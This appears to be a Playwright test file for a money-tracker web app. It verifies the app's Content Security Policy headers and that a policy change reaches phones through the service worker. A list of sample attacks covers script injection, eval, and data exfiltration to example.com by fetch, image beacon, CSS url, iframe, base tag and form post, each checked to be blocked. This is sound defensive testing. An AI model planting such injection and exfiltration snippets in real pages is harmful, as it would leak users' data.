import { execFile } from 'node:child_process'
import { cp, mkdtemp, readdir, readFile, realpath, rm, symlink, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join, relative, resolve } from 'node:path'
import { promisify } from 'node:util'
import type { Page } from '@playwright/test'
import { preview } from 'vite'
import { headersFor, type VercelConfig } from '../config/headers.ts'
import { button, main, onboard, spend } from './helpers.ts'
import { expect, test } from './test.ts'

// Every other test runs under the security policy as well (test.ts), which only means something as
// long as the first test here passes. The others are about the policy itself.

const readConfig = async (project: string) => JSON.parse(await readFile(join(project, 'vercel.json'), 'utf8')) as VercelConfig

test('every address is sent with the headers of vercel.json', async ({ request }) => {
  const config = await readConfig('.')
  const [script] = (await readdir('dist/assets')).filter((name) => name.endsWith('.js'))
  for (const path of ['/', '/lainnya/backup', '/sw.js', `/assets/${script}`]) {
    const sent = (await request.get(path)).headers()
    for (const [name, value] of Object.entries(headersFor(path, config))) expect(sent[name.toLowerCase()], `${name} of ${path}`).toBe(value)
  }
})

test('the script in the page itself runs', async ({ page }) => {
  // It sets the language and the theme before the app is there, so without the app it is the only one that can.
  await page.route('**/assets/*.js', (route) => route.abort())
  await page.addInitScript(() => {
    localStorage.setItem('mt-lang', 'en')
    localStorage.setItem('mt-theme', 'dark')
  })
  await page.goto('/')
  await expect(page.locator('html')).toHaveAttribute('lang', 'en')
  await expect(page.locator('html')).toHaveClass('dark')
})

/** What a page could be made to do with the data in it, and the part of the policy that stops it. */
const ATTEMPTS: [directive: string, attempt: () => unknown][] = [
  ['script-src-elem', () => document.body.append(Object.assign(document.createElement('script'), { textContent: 'window.harmed = true' }))],
  ['script-src-elem', () => document.body.append(Object.assign(document.createElement('script'), { src: 'https://example.com/a.js' }))],
  ['script-src-attr', () => document.body.insertAdjacentHTML('beforeend', '<p onclick="window.harmed = true">')],
  // A moment later, because Playwright allows this one during a call of its own.
  ['script-src', () => setTimeout(() => new Function('window.harmed = true')())],
  ['connect-src', () => void fetch('https://example.com', { method: 'POST', body: 'data' }).catch(() => {})],
  ['img-src', () => (new Image().src = 'https://example.com/?data')],
  ['style-src-elem', () => document.body.append(Object.assign(document.createElement('style'), { textContent: '* { background: url(https://example.com/?data) }' }))],
  ['frame-src', () => document.body.append(Object.assign(document.createElement('iframe'), { src: 'https://example.com' }))],
  ['base-uri', () => document.head.append(Object.assign(document.createElement('base'), { href: 'https://example.com' }))],
  [
    'form-action',
    () => {
      const form = Object.assign(document.createElement('form'), { action: 'https://example.com' })
      document.body.append(form)
      form.submit()
    },
  ],
]

test('what is not part of the app does not run, and nothing is sent elsewhere', async ({ page, blocked }) => {
  const sent: string[] = []
  await page.route('https://example.com/**', (route) => {
    sent.push(route.request().url())
    return route.abort()
  })
  for (const [directive, attempt] of ATTEMPTS) {
    await page.goto('/')
    blocked.length = 0
    await page.evaluate(attempt)
    await expect.poll(() => blocked.map((what) => what.split(' ')[0]), String(attempt)).toContain(directive)
    expect(await page.evaluate(() => 'harmed' in window)).toBe(false)
  }
  expect(sent).toEqual([])
  await page.close()
  blocked.length = 0
})

/** Everything that a build is made from. */
const SOURCES = ['config', 'public', 'src', 'index.html', 'package.json', 'tsconfig.app.json', 'tsconfig.json', 'vercel.json', 'vite.config.ts']

/** Every file of a build with what is in it. */
async function filesOf(folder: string): Promise<Record<string, string>> {
  const entries = (await readdir(folder, { recursive: true, withFileTypes: true })).filter((entry) => entry.isFile()).map((entry) => join(entry.parentPath, entry.name))
  return Object.fromEntries(await Promise.all(entries.map(async (file) => [relative(folder, file), await readFile(file, 'base64')] as const)))
}

/** Whether the policy that the page has lets it show a picture that is written in its own address. */
const showsWrittenPicture = (page: Page) =>
  page.evaluate(
    () =>
      new Promise<boolean>((resolve) => {
        const picture = new Image()
        picture.onload = () => resolve(true)
        picture.onerror = () => resolve(false)
        picture.src = 'data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw=='
      }),
  )

// A service worker keeps the page together with the headers it came with. A phone would go on with an
// old policy when a release changes nothing else, unless the page is another one because of it.
const PORT = 4175
test.describe('on a phone that has the app already', () => {
  test.use({ baseURL: `http://localhost:${PORT}`, serviceWorkers: 'allow' })

  test('a release with nothing but another policy takes effect after "Muat ulang"', async ({ page, blocked }) => {
    const folder = await realpath(await mkdtemp(join(tmpdir(), 'money-tracker-')))
    const project = join(folder, 'project')
    /** Builds the project as it is now, next to it: Tailwind would look for class names in a build that is in it. */
    const release = async (name: string) => {
      const outDir = join(folder, name)
      // Vite's own command, because Playwright runs with other settings than a real build.
      await promisify(execFile)(process.execPath, [resolve('node_modules/vite/bin/vite.js'), 'build', '--outDir', outDir], { cwd: project, env: { ...process.env, NODE_ENV: 'production' } })
      return preview({ root: project, configFile: join(project, 'vite.config.ts'), build: { outDir }, preview: { port: PORT, strictPort: true }, logLevel: 'error' })
    }
    let server: Awaited<ReturnType<typeof preview>> | undefined
    try {
      for (const source of SOURCES) await cp(source, join(project, source), { recursive: true })
      await symlink(resolve('node_modules'), join(project, 'node_modules'))

      server = await release('a')
      await onboard(page, 250_000)
      await spend(page, 20_000)
      await page.evaluate(() => navigator.serviceWorker.ready)
      expect((await page.goto('/'))?.fromServiceWorker()).toBe(true)
      expect(await showsWrittenPicture(page)).toBe(false)
      await server.close()

      const config = await readFile(join(project, 'vercel.json'), 'utf8')
      expect(config).toContain("img-src 'self';")
      await writeFile(join(project, 'vercel.json'), config.replace("img-src 'self';", "img-src 'self' data:;"))
      server = await release('b')
      const [a, b] = [await filesOf(join(folder, 'a')), await filesOf(join(folder, 'b'))]
      expect(Object.keys({ ...a, ...b }).filter((name) => a[name] !== b[name])).toEqual(['index.html', 'sw.js'])

      // The app opens with what it has, finds the new version and waits for the tap.
      await page.goto('/')
      await expect(page.getByText('Versi baru tersedia')).toBeVisible({ timeout: 20_000 })
      expect(await showsWrittenPicture(page)).toBe(false)
      const reloaded = page.waitForEvent('load')
      await button(page, 'Muat ulang').click()
      await reloaded
      expect(await showsWrittenPicture(page)).toBe(true)

      // And it stays, also without a connection.
      await server.close()
      expect((await page.goto('/'))?.fromServiceWorker()).toBe(true)
      expect(await showsWrittenPicture(page)).toBe(true)
      await expect(main(page)).toContainText('Saldo totalRp 230.000')
      expect(blocked.splice(0)).toEqual(['img-src data', 'img-src data'])
    } finally {
      await server?.close()
      await rm(folder, { recursive: true, force: true })
    }
  })
})
